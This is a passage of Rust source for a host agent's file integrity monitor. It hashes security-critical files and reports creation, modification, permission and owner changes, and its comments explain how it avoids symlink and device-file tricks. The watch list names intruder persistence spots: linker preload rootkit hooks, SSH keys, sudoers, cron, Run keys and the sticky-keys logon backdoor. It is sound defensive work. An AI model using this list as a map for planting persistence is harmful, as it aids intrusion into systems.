//! File integrity monitoring: SHA-256 baselines of security-critical files,
//! directories (persistence locations) and user-defined canaries.

use crate::config::Config;
use crate::hypervisor::ClusterFs;
use crate::state::{KeyList, State};
use sha2::{Digest, Sha256};
use std::cell::{OnceCell, RefCell};
use std::collections::{BTreeMap, BTreeSet};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};
use tripvex_common::{Finding, PartlyWatched, Severity};

const MAX_HASH_BYTES: u64 = 64 * 1024 * 1024;
/// Entries of one directory that are looked at. What is beyond them is not
/// watched, which the log and the dashboard say (`Fim::partly_watched`).
const MAX_DIR_ENTRIES: usize = 2000;
/// Paths that a heartbeat names as watched only in part.
const MAX_PARTLY_NAMED: usize = 10;
pub(super) const ABSENT: &str = "absent";
/// Programs that intruders replace (see `detect::updates`).
pub const PROGRAM_RULE: &str = "fim.system_binary";

#[derive(Clone, Debug)]
pub struct Watch {
    pub path: String,
    pub rule: &'static str,
    pub severity: Severity,
    pub what: &'static str,
}

fn w(path: &str, rule: &'static str, severity: Severity, what: &'static str) -> Watch {
    Watch {
        path: path.to_string(),
        rule,
        severity,
        what,
    }
}

/// Built-in watch list for the current OS.
pub fn default_watches() -> Vec<Watch> {
    use Severity::*;
    let mut v = Vec::new();
    if cfg!(target_os = "linux") {
        v.extend([
            w(
                "/etc/ld.so.preload",
                "fim.ld_preload",
                Critical,
                "dynamic linker preload (classic rootkit hook)",
            ),
            w(
                "/etc/ld.so.conf",
                "fim.ld_preload",
                High,
                "dynamic linker configuration",
            ),
            w(
                "/etc/ld.so.conf.d",
                "fim.ld_preload",
                High,
                "dynamic linker configuration",
            ),
            w(
                "/root/.ssh/authorized_keys",
                "fim.authorized_keys",
                Critical,
                "root SSH authorized keys",
            ),
            w(
                "/root/.ssh/authorized_keys2",
                "fim.authorized_keys",
                Critical,
                "root SSH authorized keys",
            ),
            w(
                "/home/*/.ssh/authorized_keys",
                "fim.authorized_keys",
                High,
                "user SSH authorized keys",
            ),
            w(
                "/home/*/.ssh/authorized_keys2",
                "fim.authorized_keys",
                High,
                "user SSH authorized keys",
            ),
            // (High: people edit their own keys. That pages, but is no reason
            // to cut the host off; root's keys are.)
            // Homes that are elsewhere (/var/lib/..., /srv/...).
            w(
                "~*/.ssh/authorized_keys",
                "fim.authorized_keys",
                High,
                "user SSH authorized keys",
            ),
            w(
                "~*/.ssh/authorized_keys2",
                "fim.authorized_keys",
                High,
                "user SSH authorized keys",
            ),
            w("/etc/passwd", "fim.passwd", Medium, "account database"),
            w("/etc/shadow", "fim.shadow", Medium, "password hashes"),
            w("/etc/group", "fim.passwd", Medium, "group database"),
            w("/etc/sudoers", "fim.sudoers", Critical, "sudo policy"),
            w("/etc/sudoers.d", "fim.sudoers", Critical, "sudo policy"),
            w(
                "/etc/ssh/sshd_config",
                "fim.sshd_config",
                High,
                "SSH daemon configuration",
            ),
            w(
                "/etc/ssh/sshd_config.d",
                "fim.sshd_config",
                High,
                "SSH daemon configuration",
            ),
            w("/etc/pam.d", "fim.pam", High, "PAM authentication stack"),
            w("/etc/crontab", "fim.cron", Medium, "system crontab"),
            w("/etc/cron.d", "fim.cron", Medium, "cron jobs"),
            w("/var/spool/cron", "fim.cron", Medium, "user crontabs"),
            w(
                "/var/spool/cron/crontabs",
                "fim.cron",
                Medium,
                "user crontabs",
            ),
            w(
                "/etc/systemd/system",
                "fim.systemd_unit",
                Medium,
                "systemd units",
            ),
            w("/etc/init.d", "fim.init", Medium, "init scripts"),
            w("/etc/rc.local", "fim.init", Medium, "boot script"),
            w(
                "/etc/profile",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/profile.d",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/bash.bashrc",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/bashrc",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w("/etc/hosts", "fim.hosts", Low, "hosts file"),
        ]);
        for bin in [
            "sshd", "sudo", "su", "login", "passwd", "bash", "sh", "ps", "netstat", "ls",
        ] {
            for dir in ["/bin", "/sbin", "/usr/bin", "/usr/sbin"] {
                v.push(Watch {
                    path: format!("{}/{}", dir, bin),
                    rule: PROGRAM_RULE,
                    severity: High,
                    what: "system binary (trojaned binaries hide intruders)",
                });
            }
        }
    } else if cfg!(target_os = "macos") {
        v.extend([
            w("/etc/sudoers", "fim.sudoers", Critical, "sudo policy"),
            w("/etc/sudoers.d", "fim.sudoers", Critical, "sudo policy"),
            w("/etc/pam.d", "fim.pam", High, "PAM authentication stack"),
            w(
                "/etc/ssh/sshd_config",
                "fim.sshd_config",
                High,
                "SSH daemon configuration",
            ),
            w(
                "/var/root/.ssh/authorized_keys",
                "fim.authorized_keys",
                Critical,
                "root SSH authorized keys",
            ),
            w(
                "/Users/*/.ssh/authorized_keys",
                "fim.authorized_keys",
                High,
                "user SSH authorized keys",
            ),
            w(
                "/Library/LaunchDaemons",
                "fim.launchd",
                Medium,
                "launch daemons (persistence)",
            ),
            w(
                "/Library/LaunchAgents",
                "fim.launchd",
                Medium,
                "launch agents (persistence)",
            ),
            w(
                "/Users/*/Library/LaunchAgents",
                "fim.launchd",
                Medium,
                "user launch agents (persistence)",
            ),
            w("/etc/hosts", "fim.hosts", Low, "hosts file"),
            w(
                "/etc/zshrc",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/profile",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
        ]);
    } else if cfg!(windows) {
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
        let pd = std::env::var("ProgramData").unwrap_or_else(|_| r"C:\ProgramData".to_string());
        v.push(Watch {
            path: format!(r"{}\System32\drivers\etc\hosts", root),
            rule: "fim.hosts",
            severity: Low,
            what: "hosts file",
        });
        v.push(Watch {
            path: format!(r"{}\Microsoft\Windows\Start Menu\Programs\StartUp", pd),
            rule: "fim.startup",
            severity: High,
            what: "all-users startup folder (persistence)",
        });
        v.push(Watch {
            path: format!(r"{}\System32\Tasks", root),
            rule: "fim.scheduled_task",
            severity: Medium,
            what: "scheduled tasks (persistence)",
        });
        for bin in [
            "sethc.exe",
            "utilman.exe",
            "osk.exe",
            "magnify.exe",
            "narrator.exe",
        ] {
            v.push(Watch {
                path: format!(r"{}\System32\{}", root, bin),
                rule: "fim.accessibility_binary",
                severity: High,
                what: "accessibility binary (sticky-keys style logon backdoor)",
            });
        }
    }
    v
}

/// Commands whose output is fingerprinted like a file (Windows autoruns).
fn command_watches() -> Vec<(&'static str, Vec<&'static str>, &'static str)> {
    if cfg!(windows) {
        vec![
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                ],
                "HKLM Run key",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce",
                ],
                "HKLM RunOnce key",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run",
                ],
                "HKLM Run key (32-bit)",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
                    "/v",
                    "Userinit",
                ],
                "Winlogon Userinit",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
                    "/v",
                    "Shell",
                ],
                "Winlogon Shell",
            ),
        ]
    } else {
        Vec::new()
    }
}

/// How much of a directory a pass got to see.
#[derive(Clone, Copy, Debug, PartialEq)]
enum Listed {
    All,
    /// It has more than `MAX_DIR_ENTRIES` entries: the others are not watched.
    Part,
    /// It could not be read this time.
    Unknown,
}

/// The first `MAX_DIR_ENTRIES`, and whether that is all of them.
fn capped(all: impl Iterator<Item = PathBuf>) -> (Vec<PathBuf>, Listed) {
    let mut v: Vec<PathBuf> = all.take(MAX_DIR_ENTRIES + 1).collect();
    if v.len() > MAX_DIR_ENTRIES {
        v.truncate(MAX_DIR_ENTRIES);
        return (v, Listed::Part);
    }
    (v, Listed::All)
}

/// Home directories in passwd-format text that no other watch covers, of
/// accounts that can log in.
fn other_homes(passwd: &str) -> (Vec<PathBuf>, Listed) {
    let mut out = BTreeSet::new();
    for l in passwd.lines() {
        let f: Vec<&str> = l.split(':').collect();
        if f.len() < 7 || f[6].ends_with("/nologin") || f[6].ends_with("/false") {
            continue;
        }
        let home = Path::new(f[5]);
        if home.is_absolute()
            && home != Path::new("/")
            && home != Path::new("/root")
            && home.parent() != Some(Path::new("/home"))
        {
            out.insert(home.to_path_buf());
        }
    }
    capped(out.into_iter())
}

/// Expand a single `*` path component; `~*` is every account's home that
/// other watches do not cover.
pub fn expand(pattern: &str) -> Vec<PathBuf> {
    expand_listed(pattern).0
}

/// The same, with what was listed for it, if anything, and how much of that
/// was seen.
fn expand_listed(pattern: &str) -> (Vec<PathBuf>, Option<(String, Listed)>) {
    if let Some(rest) = pattern.strip_prefix("~*/") {
        let (homes, listed) = crate::util::read_lossy("/etc/passwd")
            .map(|t| other_homes(&t))
            .unwrap_or((Vec::new(), Listed::Unknown));
        return (
            homes.into_iter().map(|h| h.join(rest)).collect(),
            Some(("home directories in /etc/passwd".into(), listed)),
        );
    }
    let sep = if pattern.contains('\\') && !pattern.contains('/') {
        '\\'
    } else {
        '/'
    };
    let parts: Vec<&str> = pattern.split(sep).collect();
    let Some(idx) = parts.iter().position(|p| *p == "*") else {
        return (vec![PathBuf::from(pattern)], None);
    };
    let name = parts[..=idx].join(&sep.to_string());
    let head = parts[..idx].join(&sep.to_string());
    let head = if head.is_empty() {
        sep.to_string()
    } else {
        head
    };
    let tail = parts[idx + 1..].join(&sep.to_string());
    let (mut out, listed) = match list(Path::new(&head)) {
        Ok(rd) => capped(rd.flatten().map(|e| Path::new(&head).join(e.file_name()))),
        Err(e) if gone(&e) => (Vec::new(), Listed::All),
        Err(_) => (Vec::new(), Listed::Unknown),
    };
    if !tail.is_empty() {
        out.iter_mut().for_each(|p| p.push(&tail));
    }
    out.sort();
    (out, Some((name, listed)))
}

/// Content fingerprint of one file, or `absent`.
/// The state of the path could not be determined this time.
pub(super) const UNKNOWN: &str = "unknown";

/// Does this error mean the file really is not there?
pub fn gone(e: &std::io::Error) -> bool {
    e.kind() == std::io::ErrorKind::NotFound || e.kind() == std::io::ErrorKind::NotADirectory
}

/// Open a regular file, without ever blocking. None: it is something else.
/// Whoever owns the directory can swap the file for a link to a device at any
/// moment, and just opening one can have effects (a watchdog starts, a tape
/// rewinds). So Linux first only takes hold of what is there, and opens that
/// once it is known to be a file.
pub fn open_regular(path: &Path) -> std::io::Result<Option<std::fs::File>> {
    #[cfg(target_os = "linux")]
    {
        use std::os::{fd::AsRawFd, unix::fs::MetadataExt};
        let named = path.starts_with("/proc") && !path.starts_with("/proc/self/fd");
        for again in [true, false] {
            let (at, by_name) = match hold_outside(libc::AT_FDCWD, path, 0) {
                Some(at) if !path.starts_with("/proc") => (at?, false),
                _ => (hold(libc::AT_FDCWD, path, 0)?, true),
            };
            let m = match at.metadata() {
                // (Before 3.6 it could not be looked at: opened as elsewhere.)
                Err(e) if e.raw_os_error() == Some(libc::EBADF) => break,
                Err(e) if e.raw_os_error() == Some(libc::ESTALE) && !by_name && again => continue,
                m => m?,
            };
            static PROC: std::sync::OnceLock<Option<u64>> = std::sync::OnceLock::new();
            let proc = PROC.get_or_init(|| Some(std::fs::metadata("/proc").ok()?.dev()));
            // What is read from /proc/kmsg is gone for the system's logger,
            // and anybody can have a link to it.
            if !m.is_file() || !named && Some(m.dev()) == *proc {
                return Ok(None);
            }
            match open_checked(Path::new(&format!("/proc/self/fd/{}", at.as_raw_fd()))) {
                Err(e) if gone(&e) => break, // no /proc
                // On a network file system: replaced on the server, and the
                // name still led to the old file. Looking again finds the new,
                // or does so in a minute (see `not_opened`).
                Err(e) if e.raw_os_error() == Some(libc::ESTALE) && by_name => break,
                Err(e) if e.raw_os_error() == Some(libc::ESTALE) && again => {}
                r => return r,
            }
        }
    }
    open_checked(path)
}

/// Take hold of what is at a path (as seen from the directory `from`) without
/// opening it. (Not with the standard library: built for musl, it leaves
/// O_PATH out without a word.)
#[cfg(target_os = "linux")]
pub fn hold(from: i32, path: &Path, more: i32) -> std::io::Result<std::fs::File> {
    use std::os::{fd::FromRawFd, unix::ffi::OsStrExt};
    let p = std::ffi::CString::new(path.as_os_str().as_bytes())?;
    // (Kernels before 2.6.39 ignore O_PATH: hence the other flags.)
    let flags = libc::O_PATH | libc::O_NONBLOCK | libc::O_NOCTTY | libc::O_CLOEXEC | more;
    loop {
        // SAFETY: `p` ends in a NUL byte; the new descriptor is owned by the
        // File alone.
        match unsafe { libc::openat(from, p.as_ptr(), flags) } {
            fd if fd >= 0 => return Ok(unsafe { std::fs::File::from_raw_fd(fd) }),
            _ => {
                let e = std::io::Error::last_os_error();
                if e.kind() != std::io::ErrorKind::Interrupted {
                    return Err(e);
                }
            }
        }
    }
}

/// The same for a path that a user has a hand in. Any user can have a file
/// system that never answers, and a link such as /proc/<pid>/cwd leads into
/// it: a way through one of those is refused, like a loop of links. None: this
/// kernel has no user namespaces (before 3.8), and nobody but root can have
/// such a file system out of sight.
#[cfg(target_os = "linux")]
pub fn hold_outside(from: i32, path: &Path, more: i32) -> Option<std::io::Result<std::fs::File>> {
    use std::os::{fd::FromRawFd, unix::ffi::OsStrExt};
    const OPENAT2: libc::c_long = 437;
    const NO_MAGICLINKS: u64 = 2;
    let p = match std::ffi::CString::new(path.as_os_str().as_bytes()) {
        Ok(p) => p,
        Err(e) => return Some(Err(e.into())),
    };
    let flags = libc::O_PATH | libc::O_CLOEXEC | more;
    // `struct open_how`: flags, mode, resolve.
    let how = [flags as u64, 0, NO_MAGICLINKS];
    loop {
        // SAFETY: `p` ends in a NUL byte, `how` has the size that is given,
        // and the new descriptor is owned by the File alone.
        let fd = unsafe {
            libc::syscall(
                OPENAT2,
                from,
                p.as_ptr(),
                how.as_ptr(),
                std::mem::size_of_val(&how),
            )
        };
        if fd >= 0 {
            return Some(Ok(unsafe { std::fs::File::from_raw_fd(fd as i32) }));
        }
        let e = std::io::Error::last_os_error();
        match e.raw_os_error() {
            Some(libc::EINTR) => {}
            // (Before 5.6. EPERM: a container's filter that does not know it.)
            Some(libc::ENOSYS | libc::EPERM | libc::EINVAL) => {
                return super::extended::places::user_namespaces()
                    .then(|| hold_by_hand(from, path, more));
            }
            _ => return Some(Err(e)),
        }
    }
}

/// The same, one name after the other, as the kernel would do it.
#[cfg(target_os = "linux")]
fn hold_by_hand(from: i32, path: &Path, more: i32) -> std::io::Result<std::fs::File> {
    use super::extended::places::Held;
    use std::os::{fd::AsRawFd, unix::ffi::OsStrExt};
    const MAX_LINKS: usize = 40;
    // (The kernel has no such limit, but does not need as long for one.)
    const MAX_NAMES: usize = 500;
    let error = |e: i32| Err(std::io::Error::from_raw_os_error(e));
    // The names in it, the first one last.
    let names = |p: &[u8]| -> Vec<Vec<u8>> {
        let names = p.split(|b| *b == b'/');
        let names = names.filter(|n| !n.is_empty() && *n != b".");
        names.rev().map(<[u8]>::to_vec).collect()
    };
    // Then the last one is a directory, and followed if it is a link.
    let slash = |p: &[u8]| p == b"." || p.ends_with(b"/") || p.ends_with(b"/.");
    let begin = |p: &[u8]| match p.starts_with(b"/") {
        true => hold(libc::AT_FDCWD, Path::new("/"), libc::O_DIRECTORY).map(Some),
        false => Ok(None),
    };
    let path = path.as_os_str().as_bytes();
    if path.is_empty() {
        return error(libc::ENOENT);
    }
    if path.len() >= libc::PATH_MAX as usize {
        return error(libc::ENAMETOOLONG);
    }
    let mut at = match begin(path)? {
        Some(top) => top,
        None => hold(from, Path::new("."), libc::O_DIRECTORY)?,
    };
    let mut left = names(path);
    let mut last_is_dir = slash(path) || more & libc::O_DIRECTORY != 0;
    let mut follow_last = slash(path) || more & libc::O_NOFOLLOW == 0;
    let (mut links, mut count) = (0, 0);
    while let Some(name) = left.pop() {
        count += 1;
        if count > MAX_NAMES {
            return error(libc::ELOOP);
        }
        let name = Path::new(std::ffi::OsStr::from_bytes(&name));
        let dir = !left.is_empty() || last_is_dir;
        let follow = !left.is_empty() || follow_last;
        if dir {
            // (Asked for as a directory: some are only mounted then.)
            let only = libc::O_NOFOLLOW | libc::O_DIRECTORY;
            match hold(at.as_raw_fd(), name, only) {
                Ok(next) => {
                    at = next;
                    continue;
                }
                Err(e)
                    if follow && matches!(e.raw_os_error(), Some(libc::ENOTDIR | libc::ELOOP)) => {}
                Err(e) => return Err(e),
            }
        }
        let next = hold(at.as_raw_fd(), name, libc::O_NOFOLLOW)?;
        if !follow {
            return Ok(next);
        }
        let next = Held::of(next);
        let to = match next.leads_to() {
            Ok(to) => to,
            Err(e) => match e.raw_os_error() {
                // What a process had, and it has ended.
                Some(libc::ENOENT) if next.metadata()?.file_type().is_symlink() => return Err(e),
                // No link.
                Some(libc::EINVAL | libc::ENOENT) if dir => return error(libc::ENOTDIR),
                Some(libc::EINVAL | libc::ENOENT) => {
                    return next
                        .into_file()
                        .ok_or_else(|| std::io::ErrorKind::Other.into())
                }
                // Where a process stands, too deep for the kernel to say.
                Some(libc::ENAMETOOLONG) if leads_through_a_process(&at, Path::new("/"))? => {
                    return error(libc::ELOOP)
                }
                _ => return Err(e),
            },
        };
        links += 1;
        if links > MAX_LINKS || leads_through_a_process(&at, &to)? {
            return error(libc::ELOOP);
        }
        let to = to.as_os_str().as_bytes();
        if to.is_empty() {
            return error(libc::ENOENT);
        }
        if left.is_empty() && slash(to) {
            (last_is_dir, follow_last) = (true, true);
        }
        left.extend(names(to));
        at = begin(to)?.unwrap_or(at);
    }
    Ok(at)
}

/// Does a link in this directory, with that text, lead to what a process has
/// open or stands in, whatever that text says?
#[cfg(target_os = "linux")]
fn leads_through_a_process(dir: &std::fs::File, text: &Path) -> std::io::Result<bool> {
    use std::os::{fd::AsRawFd, unix::fs::MetadataExt};
    const PROC: u64 = 0x9fa0;
    const PROC_ROOT: u64 = 1;
    // SAFETY: an all-zero statfs is valid.
    let mut s: libc::statfs = unsafe { std::mem::zeroed() };
    // SAFETY: an open descriptor, and a valid out pointer.
    if unsafe { libc::fstatfs(dir.as_raw_fd(), &mut s) } != 0 {
        // (Before 3.12 that is not possible for one that is only held.)
        let p = std::ffi::CString::new(format!("/proc/self/fd/{}", dir.as_raw_fd()))?;
        // SAFETY: `p` ends in a NUL byte, and a valid out pointer.
        if unsafe { libc::statfs(p.as_ptr(), &mut s) } != 0 {
            return Err(std::io::Error::last_os_error());
        }
    }
    #[allow(clippy::unnecessary_cast)]
    let kind = s.f_type as u64;
    // Those at the top (`self`, `mounts`) are links like any other. So are
    // those of drivers: nearly all relative, and no "socket:[1]".
    Ok(kind == PROC
        && dir.metadata()?.ino() != PROC_ROOT
        && (text.is_absolute() || text.as_os_str().as_encoded_bytes().contains(&b':')))
}

/// `fs::metadata` for such a path.
pub fn look(path: &Path) -> std::io::Result<std::fs::Metadata> {
    #[cfg(target_os = "linux")]
    if let Some(at) = hold_outside(libc::AT_FDCWD, path, 0) {
        return at?.metadata();
    }
    std::fs::metadata(path)
}

/// `fs::canonicalize` for such a path.
#[cfg(all(unix, not(target_os = "linux")))]
pub use std::fs::canonicalize as real;
#[cfg(target_os = "linux")]
pub fn real(path: &Path) -> std::io::Result<PathBuf> {
    use std::os::fd::AsRawFd;
    match hold_outside(libc::AT_FDCWD, path, 0) {
        Some(at) => {
            let at = at?;
            std::fs::read_link(format!("/proc/self/fd/{}", at.as_raw_fd()))
        }
        None => std::fs::canonicalize(path),
    }
}

/// `fs::read_link` for such a path.
pub fn link(path: &Path) -> std::io::Result<PathBuf> {
    #[cfg(target_os = "linux")]
    if let Some(at) = hold_outside(libc::AT_FDCWD, path, libc::O_NOFOLLOW) {
        return super::extended::places::Held::of(at?).leads_to();
    }
    std::fs::read_link(path)
}

/// `fs::read_dir` for such a path. (The entries have only their names right,
/// not their paths.)
pub fn list(dir: &Path) -> std::io::Result<std::fs::ReadDir> {
    #[cfg(target_os = "linux")]
    if let Some(at) = hold_outside(libc::AT_FDCWD, dir, 0) {
        use std::os::fd::AsRawFd;
        let at = at?;
        match std::fs::read_dir(format!("/proc/self/fd/{}", at.as_raw_fd())) {
            Err(e) if gone(&e) && at.metadata()?.is_dir() => {} // no /proc
            r => return r,
        }
    }
    std::fs::read_dir(dir)
}

fn open_checked(path: &Path) -> std::io::Result<Option<std::fs::File>> {
    let mut o = std::fs::OpenOptions::new();
    o.read(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        o.custom_flags(libc::O_NONBLOCK | libc::O_NOCTTY);
    }
    let f = o.open(path)?;
    Ok(f.metadata()?.is_file().then_some(f))
}

pub fn fingerprint(path: &Path) -> String {
    fingerprint_and(path, &mut |_| ())
}

/// The fingerprint; `each` gets the content it was made from, piece by piece.
pub fn fingerprint_and(path: &Path, each: &mut dyn FnMut(&[u8])) -> String {
    let meta = match look(path) {
        Ok(m) => m,
        Err(e) if gone(&e) => return ABSENT.to_string(),
        // A link loop put in a file's place is a change, not a hiccup.
        #[cfg(unix)]
        Err(e) if e.raw_os_error() == Some(libc::ELOOP) => return "special".to_string(),
        // A network home that is failing over, a permission problem: not
        // knowing is not the same as the file having been deleted.
        Err(_) => return UNKNOWN.to_string(),
    };
    if meta.is_dir() {
        return "dir".to_string();
    }
    // FIFOs, devices and sockets: never opened. Any user can put one where
    // a watched file was, and opening it as root could block forever.
    if !meta.is_file() {
        return "special".to_string();
    }
    if meta.len() > MAX_HASH_BYTES {
        let mtime = meta
            .modified()
            .ok()
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| d.as_secs())
            .unwrap_or(0);
        return format!("big:{}:{}", meta.len(), mtime);
    }
    let mut f = match open_regular(path) {
        Ok(Some(f)) => f.take(MAX_HASH_BYTES + 1),
        Ok(None) => return "special".to_string(),
        Err(e) => return not_opened(&e, super::extended::files::listening()),
    };
    let mut h = Sha256::new();
    let mut buf = [0u8; 65536];
    loop {
        match f.read(&mut buf) {
            Ok(0) => break,
            Ok(n) => {
                h.update(&buf[..n]);
                each(&buf[..n]);
            }
            Err(e) => return format!("unreadable:{:?}", e.kind()),
        }
    }
    format!(
        "{}{}",
        tripvex_common::hex(&h.finalize()),
        meta_suffix(&meta)
    )
}

/// The fingerprint of a file that is there but could not be opened. When the
/// agent has too many files open, which the listeners of the extended profile
/// can bring about, that says nothing about this one. Nor does it if the file
/// is on a network file system and was replaced on the server: the next look
/// finds the new one.
fn not_opened(e: &std::io::Error, listening: bool) -> String {
    #[cfg(unix)]
    if match e.raw_os_error() {
        Some(libc::EMFILE | libc::ENFILE) => listening,
        code => code == Some(libc::ESTALE),
    } {
        return UNKNOWN.to_string();
    }
    let _ = listening;
    format!("unreadable:{:?}", e.kind())
}

/// "|m=<mode>|u=<uid>|g=<gid>" on Unix: a setuid bit or a new owner is as
/// much a change as new content. Empty elsewhere.
fn meta_suffix(meta: &std::fs::Metadata) -> String {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        format!("|m={:o}|u={}|g={}", meta.mode(), meta.uid(), meta.gid())
    }
    #[cfg(not(unix))]
    {
        let _ = meta;
        String::new()
    }
}

/// (content, mode/owner) parts of a fingerprint.
pub fn split_fp(fp: &str) -> (&str, &str) {
    fp.split_once('|').unwrap_or((fp, ""))
}

/// Mode from a fingerprint's metadata part.
fn mode_of(meta: &str) -> Option<u32> {
    meta.split('|')
        .find_map(|p| p.strip_prefix("m="))
        .and_then(|m| u32::from_str_radix(m, 8).ok())
}

fn change(old: &str, new: &str) -> String {
    if old == ABSENT {
        return "created".into();
    }
    if new == ABSENT {
        return "deleted".into();
    }
    let ((oc, om), (nc, nm)) = (split_fp(old), split_fp(new));
    if oc == nc && om != nm {
        let (a, b) = (mode_of(om).unwrap_or(0), mode_of(nm).unwrap_or(0));
        let special = |m: u32| m & 0o6000 != 0;
        return if special(b) && !special(a) {
            format!(
                "made setuid/setgid (mode {:o} -> {:o})",
                a & 0o7777,
                b & 0o7777
            )
        } else if a != b {
            format!(
                "permissions changed (mode {:o} -> {:o})",
                a & 0o7777,
                b & 0o7777
            )
        } else {
            "owner changed".into()
        };
    }
    "modified".into()
}

/// "root (0), group adm (4)" from a fingerprint's metadata part.
fn owner_of(meta: &str) -> Option<String> {
    let id = |p: &str| meta.split('|').find_map(|x| x.strip_prefix(p));
    let named = |file: &str, id: &str| {
        let text = crate::util::read_lossy(file).unwrap_or_default();
        let name = text.lines().find_map(|l| {
            let mut f = l.split(':');
            let name = f.next()?;
            (f.nth(1) == Some(id)).then(|| crate::state::plain(name, 64))
        });
        match name {
            Some(n) => format!("{} ({})", n, id),
            None => id.to_string(),
        }
    };
    let (u, g) = (id("u=")?, id("g=")?);
    Some(format!(
        "{}, group {}",
        named("/etc/passwd", u),
        named("/etc/group", g)
    ))
}

/// When a file last changed, by the file system: when its status did where
/// that is known, which a program cannot set.
pub fn changed(m: &std::fs::Metadata) -> Option<u64> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        u64::try_from(m.ctime()).ok()
    }
    #[cfg(not(unix))]
    {
        let t = m.modified().ok()?;
        t.duration_since(std::time::UNIX_EPOCH)
            .ok()
            .map(|d| d.as_secs())
    }
}

pub fn finding(wt: &Watch, path: &str, old: &str, new: &str) -> Finding {
    let at = match new {
        ABSENT => None,
        _ => look(Path::new(path)).ok().and_then(|m| changed(&m)),
    };
    finding_at(wt, path, old, new, at)
}

/// The same, without a look at the file. `at`: when it changed.
pub fn finding_at(wt: &Watch, path: &str, old: &str, new: &str, at: Option<u64>) -> Finding {
    let mut f = plain_finding(wt, path, old, new);
    if let Some(t) = at {
        f = f.ev("changed_at", crate::util::timestamp(t));
    }
    let (was, is) = (owner_of(split_fp(old).1), owner_of(split_fp(new).1));
    if is.is_some() && was != is {
        if let Some(was) = was {
            f = f.ev("old_owner", was);
        }
        f = f.ev("new_owner", is.unwrap_or_default());
    }
    f
}

fn plain_finding(wt: &Watch, path: &str, old: &str, new: &str) -> Finding {
    let ch = change(old, new);
    let ch = ch.as_str();
    let did = match ch.split(' ').next() {
        Some("owner" | "permissions") => format!("had its {}", ch),
        _ => format!("was {}", ch),
    };
    Finding::new(wt.rule, wt.severity, format!("{} {}: {}", wt.what, ch, path))
        .key(format!("{}|{}", path, new))
        .detail(format!(
            "The {} at {} {} since the last check. Unexpected changes here are a common sign of persistence or privilege escalation.",
            wt.what, path, did
        ))
        .ev("path", path)
        .ev("change", ch)
        .ev("old_sha256", split_fp(old).0)
        .ev("new_sha256", split_fp(new).0)
        .ev("old_mode", mode_of(split_fp(old).1).map(|m| format!("{:o}", m & 0o7777)).unwrap_or_default())
        .ev("new_mode", mode_of(split_fp(new).1).map(|m| format!("{:o}", m & 0o7777)).unwrap_or_default())
}

/// Does sudo skip a file of this name in an include directory? It does so
/// because of the temporary files package managers and editors leave there.
fn sudo_skips(name: &str) -> bool {
    name.contains('.') || name.ends_with('~')
}

const MAX_SUDOERS_BYTES: u64 = 1024 * 1024;

/// Could sudo read `name` in the include directory `dir` after all, because
/// an `@include` names it? Looks at the sudoers file next to the directory
/// and at everything in it. Yes when in doubt: an include that leads
/// elsewhere, or a file that cannot be read.
fn sudo_may_include(dir: &Path, name: &str) -> bool {
    let main = dir.with_file_name("sudoers");
    let mut files = vec![main.clone()];
    match std::fs::read_dir(dir) {
        Ok(rd) => {
            for (n, e) in rd.enumerate() {
                match e {
                    Ok(e) if n < MAX_DIR_ENTRIES => files.push(e.path()),
                    _ => return true,
                }
            }
        }
        Err(e) if gone(&e) => {}
        Err(_) => return true,
    }
    files.iter().any(|f| {
        let text = match open_regular(f) {
            Ok(Some(r)) => {
                let mut b = Vec::new();
                match r.take(MAX_SUDOERS_BYTES + 1).read_to_end(&mut b) {
                    Ok(n) if n as u64 <= MAX_SUDOERS_BYTES => {
                        String::from_utf8_lossy(&b).into_owned()
                    }
                    _ => return true,
                }
            }
            // Gone since it was listed: the next pass's to judge.
            Err(e) if *f != main && gone(&e) => return false,
            // A directory in the directory is not read by sudo.
            _ => return *f == main || !f.is_dir(),
        };
        text.lines().any(|l| include_may_reach(l, f, dir, name))
    })
}

/// Could this sudoers line make sudo read `dir`/`name`, directly or through
/// a file that is not in `dir`?
fn include_may_reach(line: &str, file: &Path, dir: &Path, name: &str) -> bool {
    let Some(l) = line.trim_start().strip_prefix(['@', '#']) else {
        return false;
    };
    let (of_dir, arg) = if let Some(a) = l.strip_prefix("includedir") {
        (true, a)
    } else if let Some(a) = l.strip_prefix("include") {
        (false, a)
    } else {
        return false;
    };
    if arg.starts_with(|c: char| c.is_alphanumeric()) {
        return false; // "#includes ..." is a comment
    }
    // Quoted, escaped, a list (a:b), with the host name in it (%h) or anything
    // else out of the ordinary: not worked out here.
    let path = arg.trim_matches([' ', '\t', '\r']);
    let path = path.split([' ', '\t']).next().unwrap_or("");
    if path.is_empty()
        || !path
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "/._-~+@".contains(c))
    {
        return true;
    }
    let path = file.parent().unwrap_or(Path::new("/")).join(path);
    if of_dir {
        return !same_dir(&path, dir);
    }
    let in_dir = path.parent().is_some_and(|p| same_dir(p, dir));
    // (macOS file names ignore case.)
    !in_dir
        || path
            .file_name()
            .is_none_or(|n| n.to_string_lossy().eq_ignore_ascii_case(name))
}

const MAX_LD_CONF_BYTES: u64 = 256 * 1024;

/// Could the dynamic linker's configuration make it read `name` in the
/// directory `dir`? Nothing in there is read by itself, only what an `include`
